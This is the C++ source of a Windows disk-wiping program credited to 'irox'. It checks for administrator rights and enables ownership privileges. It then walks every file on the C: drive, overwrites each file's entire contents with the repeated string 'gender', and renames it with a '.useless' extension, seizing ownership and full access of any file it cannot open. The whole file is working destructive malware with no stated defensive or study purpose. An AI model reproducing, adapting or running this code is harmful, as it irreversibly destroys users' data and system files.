// gender
// written by irox.

#include <system_error>
#include <windows.h>
#include <iostream>
#include <string>
#include <filesystem>
#include <vector>
#include <fstream>
#include <iterator>
#include <cstdlib>
#include <aclapi.h>
#include <sddl.h>

namespace fs = std::filesystem;

bool is_elevated() {
    HANDLE token = nullptr;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;

    TOKEN_ELEVATION elevation{};
    DWORD size = sizeof(elevation);

    bool elevated =
        GetTokenInformation(
            token,
            TokenElevation,
            &elevation,
            sizeof(elevation),
            &size
        ) &&
        elevation.TokenIsElevated;

    CloseHandle(token);
    return elevated;
}

bool enable_privilege(LPCWSTR privilege) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(),
                         TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                         &token))
        return false;

    TOKEN_PRIVILEGES tp{};
    if (!LookupPrivilegeValueW(nullptr, privilege, &tp.Privileges[0].Luid)) {
        CloseHandle(token);
        return false;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    DWORD err = GetLastError();
    CloseHandle(token);
    return ok && err == ERROR_SUCCESS;
}

bool take_ownership(const fs::path& path) {
    // Get current user's SID
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;

    DWORD len = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &len);
    std::vector<BYTE> buf(len);
    TOKEN_USER* user = nullptr;
    bool ok = GetTokenInformation(token, TokenUser, buf.data(), len, &len)
        && (user = reinterpret_cast<TOKEN_USER*>(buf.data()));

    CloseHandle(token);
    if (!ok) return false;

    DWORD rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()),
        SE_FILE_OBJECT,
        OWNER_SECURITY_INFORMATION,
        user->User.Sid,
        nullptr, nullptr, nullptr);
    if (rc != ERROR_SUCCESS) return false;

    EXPLICIT_ACCESSW ea{};
    ea.grfAccessPermissions = FILE_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = SUB_CONTAINERS_AND_OBJECTS_INHERIT;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.ptstrName = reinterpret_cast<LPWSTR>(user->User.Sid);

    PACL acl = nullptr;
    if (SetEntriesInAclW(1, &ea, nullptr, &acl) != ERROR_SUCCESS)
        return false;

    rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()),
        SE_FILE_OBJECT,
        DACL_SECURITY_INFORMATION,
        nullptr, nullptr, acl, nullptr);

    LocalFree(acl);
    return rc == ERROR_SUCCESS;
}

bool fill_bs(const fs::path& path) {
    // strip read-only attribute if present
    DWORD attrs = GetFileAttributesW(path.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES)
        return false;
    if (attrs & FILE_ATTRIBUTE_READONLY)
        SetFileAttributesW(path.c_str(), attrs & ~FILE_ATTRIBUTE_READONLY);

    std::error_code ec;
    auto size = fs::file_size(path, ec);
    if (ec) return false;

    HANDLE h = CreateFileW(
        path.c_str(),
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        nullptr,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        nullptr);
    if (h == INVALID_HANDLE_VALUE)
        return false;

    static const char gender[] = { 0x67, 0x65, 0x6E, 0x64, 0x65, 0x72 };
    char buffer[6 * 2048]; // multiple of 6 so the pattern stays aligned
    for (size_t i = 0; i < sizeof(buffer); ++i)
        buffer[i] = gender[i % 6];

    unsigned long long remaining = size;
    while (remaining > 0) {
        DWORD chunk = static_cast<DWORD>(
            remaining < sizeof(buffer) ? remaining : sizeof(buffer));
        DWORD written = 0;
        if (!WriteFile(h, buffer, chunk, &written, nullptr) || written != chunk) {
            CloseHandle(h);
            return false;
        }
        remaining -= chunk;
    }

    CloseHandle(h);
    return true;
}


int main() {
    if (!is_elevated()) {
        std::cerr << "run as admin.";
        return 1;
    }

    if (!enable_privilege(L"SeTakeOwnershipPrivilege"))
        std::cerr << "warning: couldn't enable SeTakeOwnershipPrivilege\n";
    if (!enable_privilege(L"SeRestorePrivilege"))
        std::cerr << "warning: couldn't enable SeRestorePrivilege\n";

    int count = 0;
    const char gender[] = { 0x67, 0x65, 0x6E, 0x64, 0x65, 0x72 };
    printf(">;3");

    fs::path root = "C:\\";

    if (fs::exists(root) && fs::is_directory(root)) {
        auto options = fs::directory_options::skip_permission_denied;
        for (const auto& entry : fs::recursive_directory_iterator(root, options)) {
            if (!fs::is_regular_file(entry.status()))
                continue;

            fs::path oldpath = entry.path();

            std::string name = oldpath.filename().string();
            if (name.starts_with("gender") && name.ends_with(".useless"))
                continue;
            std::string stem = oldpath.stem().string();
            std::string filname = "gender" + std::to_string(count) + "_" + stem + ".useless";
            fs::path newpath = oldpath.parent_path() / filname;

            //std::cout << "[RENAME] " << oldpath << " -> " << newpath << '\n';

            std::error_code ec;
                if (!fill_bs(oldpath)) {
                    take_ownership(oldpath);
                    if (!fill_bs(oldpath))
                        continue;
                }

                fs::rename(oldpath, newpath, ec);
                if (ec) {
                    ec.clear();
                    take_ownership(oldpath);
                fs::rename(oldpath, newpath, ec);
                if (ec) {
                    ec.clear();
                    continue;
                }
            }
            count++;
        }
    }

    return 0;
}
